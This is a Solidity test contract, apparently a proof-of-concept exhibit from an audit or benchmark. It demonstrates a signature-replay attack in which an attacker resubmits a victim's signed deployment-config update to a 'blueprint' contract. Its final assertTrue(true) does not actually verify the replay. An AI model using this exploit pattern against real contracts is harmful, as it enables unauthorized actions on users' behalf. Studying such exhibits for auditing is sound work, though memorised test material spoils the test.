// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_439_L03_r1 is ExhibitHarness {
    uint256 constant BOB_PK = 0xB0B;
    address bob;
    address alice;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        bob = vm.addr(BOB_PK);
        alice = address(0xA11CE);
        _victim(bob);
        _attacker(alice);

        // Admin enables mockToken as payment address with zero cost
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        // Bob creates agent with token (sets deploymentOwners)
        vm.prank(bob);
        bytes32 rid = blueprint.createAgentWithToken(
            projectId, "proposal", dummyAddress, "serverURL", address(mockToken)
        );

        // Worker picks up the request
        address worker = address(0xBEEF);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, rid);

        // Bob signs an update
        string memory cfg = "updatedConfig";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, cfg, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(BOB_PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Alice submits with tokenAddress = address(0)
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(0), projectId, rid, cfg, sig);

        // Replay the same signature
        vm.prank(alice);
        blueprint.updateWorkerDeploymentConfigWithSig(address(0), projectId, rid, cfg, sig);

        assertTrue(true, "replay succeeded");
    }
}
